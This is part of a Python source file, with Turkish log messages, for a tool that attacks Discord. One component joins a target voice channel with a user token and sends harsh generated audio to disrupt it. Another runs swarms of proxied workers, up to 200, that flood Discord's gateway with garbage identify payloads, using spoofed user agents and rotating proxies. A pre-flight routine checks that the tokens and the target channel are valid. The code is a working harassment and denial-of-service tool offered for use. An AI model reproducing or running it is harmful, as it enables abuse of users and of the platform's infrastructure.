                    code = msg.data
                    reason = VOICE_CLOSE_CODES.get(code, msg.extra or "?")
                    self.metrics["close_codes"][code] = \
                        self.metrics["close_codes"].get(code, 0) + 1
                    if code == 4004:
                        Log.err(f"t2 4004 AUTH FAIL — token2 geçersiz/yanlış tip, ÇIKILIYOR")
                        self._fatal = True; self.stop.set()
                    else:
                        Log.warn(f"t2 gw closed code={code} ({reason})")
                    return
                elif msg.type == aiohttp.WSMsgType.ERROR:
                    Log.debug(f"t2 gw err {self.gw_ws.exception()}"); return
                else:
                    continue

                op = pkt.get("op"); t = pkt.get("t"); d = pkt.get("d") or {}
                if pkt.get("s") is not None: self.seq = pkt["s"]
                Log.debug(f"t2 gw op={op} t={t}")

                if op == 10:
                    self.hb_interval = d["heartbeat_interval"] / 1000.0
                    if self.hb_task: self.hb_task.cancel()
                    self.hb_task = asyncio.create_task(self._gw_hb())
                    await self.gw_ws.send_json({"op": OP_IDENTIFY, "d": {
                        "token": self.token, "capabilities": 125,
                        "properties": {"os":"Windows","browser":"Chrome","device":"",
                                       "browser_user_agent": rand_ua()},
                        "compress": False, "guild_subscriptions": True,
                        "presence": {"status":"online","since":0,"activities":[],"afk":False}}})
                elif op == 0:
                    if t == "READY":
                        self.self_id = d["user"]["id"]
                        Log.ok(f"t2 READY ({d['user']['username']}) — GUILD_CREATE bekleniyor")
                    elif t == "GUILD_CREATE":
                        gid = str(d.get("id"))
                        if gid == str(self.cfg.guild_id):
                            Log.ok(f"t2 GUILD_CREATE ({gid}) — op4 gönderiliyor")
                            self._guild_ready.set()
                            self._enqueue_op4()
                    elif t == "VOICE_STATE_UPDATE":
                        uid = str(d.get("user_id") or "")
                        if self.self_id and uid == str(self.self_id):
                            ch = d.get("channel_id")
                            Log.debug(f"t2 VSU ch={ch} sid={d.get('session_id')}")
                            if ch:
                                self.voice_session_id = d.get("session_id")
                                self._op4_retry_count = 0
                                self._check_voice_ready()
                            else:
                                Log.warn("t2 VSU null channel — kicked/rejected")
                                self.voice_session_id = None
                                self._voice_ready.clear(); self._audio_ready.clear()
                    elif t == "VOICE_SERVER_UPDATE":
                        Log.debug(f"t2 VSU ep={d.get('endpoint')} "
                                  f"gid={d.get('guild_id')} tok={'set' if d.get('token') else 'null'}")
                        if str(d.get("guild_id") or self.cfg.guild_id) == str(self.cfg.guild_id):
                            self.voice_token = d.get("token")
                            self.voice_endpoint = d.get("endpoint")
                            self._check_voice_ready()
                elif op == 7:
                    return
                elif op == 9:
                    Log.warn(f"t2 gw invalid session (d={d})"); return
        finally:
            for task in (self.hb_task, self._op4_sender_task,
                         self._op4_watchdog_task, self._guild_timeout_task):
                if task: task.cancel()
            for task in (self.hb_task, self._op4_sender_task,
                         self._op4_watchdog_task, self._guild_timeout_task):
                if task:
                    with suppress(Exception): await asyncio.gather(task, return_exceptions=True)
            self.hb_task = self._op4_sender_task = self._op4_watchdog_task = \
                self._guild_timeout_task = None
            await _cleanup(self.gw_ws, self.gw_session)
            self.gw_ws = None; self.gw_session = None

    async def _gw_hb(self):
        while not self.stop.is_set() and self.gw_ws and not self.gw_ws.closed:
            with suppress(Exception):
                await self.gw_ws.send_json({"op": OP_HEARTBEAT, "d": self.seq})
            await asyncio.sleep(self.hb_interval)

    async def _voice_loop(self):
        while not self.stop.is_set() and not self._fatal:
            try: await self._voice_once()
            except asyncio.CancelledError: return
            except Exception as e: Log.err(f"t2 voice {type(e).__name__}: {e}")
            self._audio_ready.clear()
            self.metrics["voice_reconnects"] += 1
            await asyncio.sleep(1.0)

    async def _voice_once(self):
        with suppress(asyncio.TimeoutError):
            await asyncio.wait_for(self._voice_ready.wait(), timeout=VOICE_READY_TIMEOUT)
        if not self._voice_ready.is_set():
            Log.debug("t2 voice_ready timeout"); return

        host, port = _parse_endpoint(self.voice_endpoint or "")
        if not host:
            Log.err(f"t2 endpoint parse fail: '{self.voice_endpoint}'")
            self._voice_ready.clear(); return
        url = f"wss://{host}/?v=4"
        Log.info(f"t2 voice ws → {host}:{port}")

        ws = sess = None; last_err = None
        for attempt in range(VOICE_WS_RETRY):
            proxy = None if self.voice_direct else self.pool.get()
            try:
                ws, sess = await ws_connect_proxied(url, proxy, {
                    "User-Agent": rand_ua(), "Origin": "https://discord.com"})
                self.pool.report_ok(proxy); break
            except asyncio.CancelledError:
                raise
            except BaseException as e:
                last_err = e
                self.pool.report_fail(proxy, exc=e)
                ws = sess = None
                if attempt < VOICE_WS_RETRY - 1:
                    await asyncio.sleep(0.5)
        if not ws:
            Log.debug(f"t2 voice ws fail x{VOICE_WS_RETRY}: {type(last_err).__name__}")
            self._voice_ready.clear()
            self.voice_session_id = None
            return

        self.voice_ws = ws; self.voice_session = sess
        try:
            await self.voice_ws.send_json({"op": 0, "d": {
                "server_id": self.cfg.guild_id,
                "user_id": self.self_id,
                "session_id": self.voice_session_id,
                "token": self.voice_token,
                "video": False}})
            self.metrics["handshake"] += 1
            Log.debug("t2 voice op0 sent")

            got_op2 = False; got_op4 = False
            voice_hb_interval = VOICE_HB_DEFAULT

            while not self.stop.is_set():
                if not got_op2: to = 15.0
                elif not got_op4: to = 10.0
                else: to = 60.0
                try:
                    msg = await asyncio.wait_for(self.voice_ws.receive(), timeout=to)
                except asyncio.TimeoutError:
                    stage = "op2" if not got_op2 else ("op4" if not got_op4 else "keepalive")
                    Log.warn(f"t2 voice recv timeout ({stage})")
                    self.voice_session_id = None
                    self._voice_ready.clear()
                    return

                if msg.type == aiohttp.WSMsgType.TEXT:
                    try: pkt = _loads(msg.data)
                    except Exception: continue
                elif msg.type in (aiohttp.WSMsgType.CLOSE,
                                   aiohttp.WSMsgType.CLOSING,
                                   aiohttp.WSMsgType.CLOSED):
                    code = msg.data
                    reason = VOICE_CLOSE_CODES.get(code, msg.extra or "?")
                    self.metrics["close_codes"][code] = \
                        self.metrics["close_codes"].get(code, 0) + 1
                    if code == 4004:
                        Log.err("t2 voice 4004 AUTH FAIL — çıkılıyor")
                        self._fatal = True; self.stop.set()
                    else:
                        Log.warn(f"t2 voice closed code={code} ({reason})")
                    if code in (4014, 4015):
                        self.voice_session_id = None
                        self._voice_ready.clear()
                        self._enqueue_op4()
                    return
                elif msg.type == aiohttp.WSMsgType.ERROR:
                    Log.debug(f"t2 voice err {self.voice_ws.exception()}"); return
                else:
                    continue

                op = pkt.get("op"); d = pkt.get("d") or {}
                Log.debug(f"t2 voice op={op}")

                if op == 2:
                    got_op2 = True
                    self.ssrc = d["ssrc"]
                    server_ip = d["ip"]; server_port = int(d["port"])
                    self.server_addr = (server_ip, server_port)
                    modes = d.get("modes", []) or []
                    for pref in ("aead_xchacha20_poly1305_rtpsize",
                                 "xsalsa20_poly1305_suffix", "xsalsa20_poly1305"):
                        if pref in modes:
                            self.mode = pref; break
                    else:
                        self.mode = modes[0] if modes else "aead_xchacha20_poly1305_rtpsize"
                    Log.ok(f"t2 op2 ssrc={self.ssrc} {server_ip}:{server_port} "
                           f"chosen={self.mode}")

                    self.udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    self.udp_sock.setblocking(False)
                    loop = asyncio.get_running_loop()
                    req = struct.pack(">BBH", 0, 1, 70) + struct.pack("<I", self.ssrc) + b'\x00' * 66
                    our_ip = "0.0.0.0"; our_port = 0
                    with suppress(Exception):
                        await loop.sock_sendto(self.udp_sock, req, self.server_addr)
                    try:
                        data, _ = await asyncio.wait_for(
                            loop.sock_recvfrom(self.udp_sock, 74), timeout=5.0)
                        if len(data) >= 74:
                            our_ip = data[8:8+64].split(b'\x00',1)[0].decode(errors='ignore')
                            our_port = struct.unpack(">H", data[72:74])[0]
                            if our_ip and our_ip != "0.0.0.0":
                                self.metrics["udp_ok"] += 1
                                Log.ok(f"t2 UDP discover {our_ip}:{our_port}")
                    except asyncio.TimeoutError:
                        Log.warn("t2 UDP discovery timeout — --voice-direct dene")
                    with suppress(Exception):
                        await self.voice_ws.send_json({"op": 1, "d": {
                            "protocol": "udp",
                            "data": {"address": our_ip, "port": our_port, "mode": self.mode}}})
                elif op == 4:
                    got_op4 = True
                    self.secret_key = bytes(d["secret_key"])
                    self.mode = d.get("mode", self.mode)
                    self.dave_version = int(d.get("dave_protocol_version", 0) or 0)
                    self.metrics["desc"] += 1
                    Log.ok(f"t2 desc mode={self.mode} keylen={len(self.secret_key)} "
                           f"dave={self.dave_version}")
                    if self.dave_version > 0:
                        self.metrics["dave"] += 1
                        Log.warn(f"t2 DAVE v{self.dave_version} aktif")
                    self._init_audio()
                    self.crypto_counter = 0
                    with suppress(Exception):
                        await self.voice_ws.send_json({"op": 5, "d": {
                            "speaking": 1, "delay": 0, "ssrc": self.ssrc}})
                    await asyncio.sleep(0.05)
                    self._audio_ready.set()
                elif op == 6: pass
                elif op == 8:
                    voice_hb_interval = d.get("heartbeat_interval", 41250) / 1000.0
                    if self.voice_hb_task: self.voice_hb_task.cancel()
                    self.voice_hb_task = asyncio.create_task(self._voice_hb(voice_hb_interval))
                elif op == 9:
                    Log.warn("t2 voice op9 invalid session")
                    self._voice_ready.clear(); self._audio_ready.clear()
                    self.voice_session_id = None
                    self._enqueue_op4()
                    return
                elif op == 13:
                    if d.get("user_id") == self.self_id:
                        Log.warn("t2 voice op13 disconnect")
                        self.voice_session_id = None
                        return
        finally:
            self._audio_ready.clear()
            if self.voice_hb_task:
                self.voice_hb_task.cancel()
                with suppress(Exception): await asyncio.gather(self.voice_hb_task, return_exceptions=True)
                self.voice_hb_task = None
            if self.udp_sock:
                with suppress(Exception): self.udp_sock.close()
                self.udp_sock = None
            await _cleanup(self.voice_ws, self.voice_session)
            self.voice_ws = None; self.voice_session = None

    async def _voice_hb(self, interval):
        while not self.stop.is_set() and self.voice_ws and not self.voice_ws.closed:
            with suppress(Exception):
                await self.voice_ws.send_json({"op": 3, "d": int(time.time()*1000)})
            await asyncio.sleep(interval)

    def _encrypt_packet(self, opus, header, counter):
        mode = self.mode or "xsalsa20_poly1305"
        if mode == "aead_xchacha20_poly1305_rtpsize":
            nonce = header + struct.pack("<I", counter) + b"\x00"*8
            enc = crypto_aead_xchacha20poly1305_ietf_encrypt(opus, b"", nonce, self.secret_key)
            return header + struct.pack("<I", counter) + enc
        elif mode == "xsalsa20_poly1305_suffix":
            suffix = os.urandom(12)
            box = nacl.secret.SecretBox(self.secret_key)
            enc = box.encrypt(opus, header + suffix).ciphertext
            return header + enc + suffix
        else:
            box = nacl.secret.SecretBox(self.secret_key)
            enc = box.encrypt(opus, header + b"\x00"*12).ciphertext
            return header + enc

    async def _audio_sender(self):
        loop = asyncio.get_running_loop()
        with suppress(asyncio.TimeoutError):
            await asyncio.wait_for(self._audio_ready.wait(), timeout=120)
        if not self._audio_ready.is_set(): return
        Log.ok(f"t2 audio AKTİF profile={self.audio_profile}")
        next_send = time.monotonic()
        while not self.stop.is_set() and self._audio_ready.is_set():
            try:
                pcm = self._harsh_pcm(960)
                opus = self.encoder.encode(pcm, 960)
                header = self._rtp_header()
                counter = self.crypto_counter & 0xFFFFFFFF
                self.crypto_counter = (self.crypto_counter + 1) & 0xFFFFFFFF
                packet = self._encrypt_packet(opus, header, counter)
                if self.udp_sock and self.server_addr:
                    with suppress(Exception):
                        await loop.sock_sendto(self.udp_sock, packet, self.server_addr)
                    self.metrics["frames"] += 1
            except Exception as e:
                Log.debug(f"audio send err {type(e).__name__}")
                await asyncio.sleep(0.1); continue
            next_send += 0.02
            delay = next_send - time.monotonic()
            if delay > 0: await asyncio.sleep(delay)
            else: next_send = time.monotonic()

    async def run(self):
        if not _VOICE_OK:
            Log.err("ses deps eksik"); return
        await asyncio.gather(self._gateway_loop(), self._voice_loop(),
                             self._audio_sender(), return_exceptions=True)


# ---------------- VolumeAttacker ----------------
class VolumeAttacker:
    _uid = 0
    def __init__(self, cfg, pool, stop, shared):
        VolumeAttacker._uid += 1
        self.id = VolumeAttacker._uid
        self.cfg = cfg; self.pool = pool; self.stop = stop; self.shared = shared
        self.last_attempt = 0.0
        self.metrics = {"conn":0,"sent":0,"fail":0}
        self._targets = ["wss://gateway.discord.gg/?v=10&encoding=json",
                         "wss://gateway.discord.gg/",
                         "wss://gateway-us-east1-b.discord.gg/?v=10&encoding=json"]
    def is_stale(self): return (time.monotonic()-self.last_attempt) > WORKER_STALE_SEC
    def _garbage(self):
        return {"op":2,"d":{"token":"garbage_"+str(random.randint(1,10**9)),
                            "capabilities":125,
                            "properties":{"os":"Windows","browser":"Chrome","device":""},
                            "compress":False}}
    async def cycle(self):
        self.last_attempt = time.monotonic()
        target = random.choice(self._targets)
        proxy = self.pool.get()
        if not proxy:
            await asyncio.sleep(0.05); return
        ws = sess = None
        try:
            ws, sess = await ws_connect_proxied(target, proxy, {
                "User-Agent": rand_ua(), "Origin": "https://discord.com"}, timeout=WS_CONNECT_TIMEOUT)
            self.metrics["conn"] += 1
            with suppress(Exception):
                await asyncio.wait_for(ws.send_json(self._garbage()), timeout=2.0)
                self.metrics["sent"] += 1
            with suppress(Exception):
                await asyncio.wait_for(ws.receive(), timeout=1.5)
            self.pool.report_ok(proxy)
        except asyncio.CancelledError:
            raise
        except BaseException as e:
            self.metrics["fail"] += 1
            self.pool.report_fail(proxy, exc=e)
        finally:
            await _cleanup(ws, sess)
    async def run(self):
        while not self.stop.is_set():
            try: await self.cycle()
            except asyncio.CancelledError: return
            except Exception: pass
            with suppress(asyncio.CancelledError):
                await asyncio.sleep(random.uniform(0.03, 0.1))


class AttackerManager:
    def __init__(self, cfg, pool, stop, shared):
        self.cfg = cfg; self.pool = pool; self.stop = stop; self.shared = shared
        self.workers = {}
    def _spawn(self):
        w = VolumeAttacker(self.cfg, self.pool, self.stop, self.shared)
        self.workers[w.id] = (w, asyncio.create_task(w.run()))
    async def _kill(self, wid):
        entry = self.workers.pop(wid, None)
        if not entry: return
        _, t = entry; t.cancel()
        with suppress(asyncio.CancelledError):
            await asyncio.gather(t, return_exceptions=True)
    async def run(self):
        for _ in range(self.cfg.attackers): self._spawn()
        while not self.stop.is_set():
            while len(self.workers) < self.cfg.attackers: self._spawn()
            for wid, (w, t) in list(self.workers.items()):
                if t.done() or w.is_stale():
                    await self._kill(wid); self._spawn()
            try:
                self.pool.new_event.clear()
                with suppress(asyncio.TimeoutError):
                    await asyncio.wait_for(self.pool.new_event.wait(), timeout=WATCHDOG_INTERVAL)
            except asyncio.CancelledError: return
            with suppress(asyncio.CancelledError):
                await asyncio.sleep(0.15)
        for wid in list(self.workers.keys()): await self._kill(wid)
    def total_metrics(self):
        m = {"conn":0,"sent":0,"fail":0}
        for w, _ in self.workers.values():
            for k in m: m[k] += w.metrics[k]
        return m


async def diagnose(cfg):
    try:
        async with aiohttp.ClientSession(connector=_make_connector()) as s:
            async with s.get(f"{API}/users/@me", headers={"Authorization": cfg.token}) as r:
                if r.status != 200:
                    Log.err(f"[diag] token1 invalid (HTTP {r.status})"); return False
                u1 = await r.json()
                Log.ok(f"[diag] token1 = {u1['username']} bot={u1.get('bot', False)}")

            async with s.get(f"{API}/users/@me", headers={"Authorization": cfg.token2}) as r:
                if r.status != 200:
                    Log.err(f"[diag] token2 invalid (HTTP {r.status})"); return False
                u2 = await r.json()
                Log.ok(f"[diag] token2 = {u2['username']} bot={u2.get('bot', False)}")
                if u2.get("bot"):
                    Log.err("[diag] token2 BOT — user token ister!")

            async with s.get(f"{API}/guilds/{cfg.guild_id}/members/{u2['id']}",
                             headers={"Authorization": cfg.token2}) as r:
                if r.status == 404:
                    Log.err(f"[diag] token2 guild üyesi DEĞİL"); return False
                elif r.status == 200:
                    m2 = await r.json()
                    Log.ok(f"[diag] token2 guild'de, roles={len(m2.get('roles',[]))}")

            async with s.get(f"{API}/channels/{cfg.channel_id}",
                             headers={"Authorization": cfg.token}) as r:
                if r.status != 200:
                    Log.err(f"[diag] channel fail (HTTP {r.status})"); return False
                ch = await r.json()
                tname = CHANNEL_TYPES.get(ch['type'], f"type_{ch['type']}")
                Log.ok(f"[diag] channel '{ch['name']}' type={tname}")
                if ch['type'] not in (2, 13):
                    Log.err(f"[diag] kanal voice/stage DEĞİL")

            async with s.get(f"{API}/channels/{cfg.channel_id}",
                             headers={"Authorization": cfg.token2}) as r:
                if r.status == 403:
                    Log.err("[diag] token2 kanala erişemiyor (VIEW yok)"); return False

            Log.ok("[diag] pre-flight OK")
            return True
    except BaseException as e:
        Log.err(f"[diag] fail: {type(e).__name__}: {e}")
        return False


def parse_args():
    p = argparse.ArgumentParser(description="ses s1k1cii xddqweee")
    p.add_argument("--guild"); p.add_argument("--channel")
    p.add_argument("--token1"); p.add_argument("--token2")
    p.add_argument("--attackers", type=int); p.add_argument("--duration", type=int)
    p.add_argument("--webhook")
    p.add_argument("--log-level", choices=["debug","info","warn","err"])
    p.add_argument("--log-file")
    p.add_argument("--audio", choices=AUDIO_PROFILES)
    p.add_argument("--diag", action="store_true")
    p.add_argument("--voice-direct", action="store_true")
    p.add_argument("--no-refresh", action="store_true",
                   help="Proxy refresh döngüsünü kapat (kaynak tüketimi için)")
    return p.parse_args()


async def main():
    print("=" * 62)
    print("  ses s1k1cii xddqweee")
    print("=" * 62)

    args = parse_args()
    gid = args.guild or input("Sunucu ID > ").strip()
    cid = args.channel or input("Ses Kanalı ID > ").strip()
    tok1 = args.token1 or input("Token 1 > ").strip()
    tok2 = args.token2 or input("Token 2 > ").strip()
    if not (gid and cid and tok1 and tok2):
        Log.err("Eksik"); return

    atts = args.attackers or int(input("Attackers (30) > ").strip() or "30")
    duration = args.duration or 0
    webhook_url = args.webhook or ""
    log_level = args.log_level or "info"
    log_file = args.log_file or ""
    audio = args.audio or "harsh"

    cfg = Config(guild_id=gid, channel_id=cid, token=tok1, token2=tok2,
                 attackers=max(1, min(int(atts), 200)),
                 duration=int(duration), webhook_url=webhook_url,
                 log_level=log_level, log_file=log_file, audio_profile=audio,
                 refresh_proxies=not args.no_refresh)
    try: cfg.validate()
    except ValueError as e:
        Log.err(str(e)); return

    Log.set_level(cfg.log_level)
    Log.set_file(cfg.log_file)

    if args.diag:
        Log.info("=== DIAG MODE ===")
        ok = await diagnose(cfg)
        Log.ok("Diag OK" if ok else "Diag: sorun var")
        return

    Log.info(f"Token1: {cfg.redacted(tok1)}  Token2: {cfg.redacted(tok2)}")
    Log.info(f"Sunucu: {gid}  Kanal: {cid}")
    Log.info(f"Atk={cfg.attackers} audio={cfg.audio_profile} "
             f"voice_direct={args.voice_direct} refresh={cfg.refresh_proxies}")

    stop = asyncio.Event()
    def _sig(*_):
        Log.warn("Sinyal"); stop.set()
    for s in (signal.SIGINT, signal.SIGTERM):
        with suppress(NotImplementedError, AttributeError):
            asyncio.get_running_loop().add_signal_handler(s, _sig)

    if cfg.duration > 0:
        async def _timer():
            await asyncio.sleep(cfg.duration); Log.warn("süre bitti"); stop.set()
        asyncio.create_task(_timer())

    pool = ProxyPool()
    shared = {"voice_users": {}, "self_id": None, "have_move": False}

    wh = Webhook(cfg.webhook_url, stop) if cfg.webhook_url else None

    existing = load_existing()
    if existing:
        Log.info(f"proxies.txt: {len(existing)} doğrulanıyor...")
        sem = asyncio.Semaphore(INITIAL_CHECK_SEM)
        async def _chk(p):
            async with sem:
                return p if await http_get_proxied(PROXY_CHECK_URL, p, PROXY_CHECK_TIMEOUT) == 200 else None
        results = await asyncio.gather(*[_chk(p) for p in existing], return_exceptions=True)
        ok = [r for r in results if isinstance(r, str)]
        if ok: await pool.add_bulk(ok)

    gw = GatewayClient(cfg, pool, stop, shared, wh)
    am = AttackerManager(cfg, pool, stop, shared)
    va = VoiceAttacker(cfg, pool, stop, shared, wh,
                       voice_direct=getattr(args, "voice_direct", False))

    tasks = [asyncio.create_task(gw.run()),
             asyncio.create_task(am.run()),
             asyncio.create_task(va.run())]
    if cfg.refresh_proxies:
        refresher = Refresher(pool, stop)
        tasks.append(asyncio.create_task(refresher.loop()))
    if wh:
        tasks.append(asyncio.create_task(wh.run()))

    async def _monitor():
        while not stop.is_set():
            await asyncio.sleep(5)
            cnt = len(shared["voice_users"].get(cfg.channel_id, set()))
            vm = am.total_metrics()
            cc = va.metrics.get("close_codes", {})
            cc_s = ",".join(f"{k}:{v}" for k,v in cc.items()) if cc else "-"
            Log.info(
                f"Kanal:{cnt} MOVE:{shared.get('have_move')} "
                f"Havuz:{pool.size()} Atk:{len(am.workers)} "
                f"t1[op4:{gw.metrics['op4']} kick:{gw.metrics['kicks']}] "
                f"t2[op4:{va.metrics['op4']} hs:{va.metrics['handshake']} "
                f"op2:{va.metrics['udp_ok']} desc:{va.metrics['desc']} "
                f"fr:{va.metrics['frames']} dave:{va.metrics['dave']} "
                f"rec:{va.metrics['voice_reconnects']} cc:{cc_s}] "
                f"vol[sent:{vm['sent']} fail:{vm['fail']}] "
                f"t1R:{gw.ready} t2A:{va._audio_ready.is_set()} "
                f"fatal={gw._fatal or va._fatal}")
    tasks.append(asyncio.create_task(_monitor()))

    try:
        await stop.wait()
    finally:
        for t in tasks: t.cancel()
        with suppress(asyncio.CancelledError):
            await asyncio.gather(*tasks, return_exceptions=True)
        pool.save()
        Log.ok(f"Kapandı pool={pool.size()} {pool.health()}")


if __name__ == "__main__":
    try: asyncio.run(main())
    except KeyboardInterrupt: pass
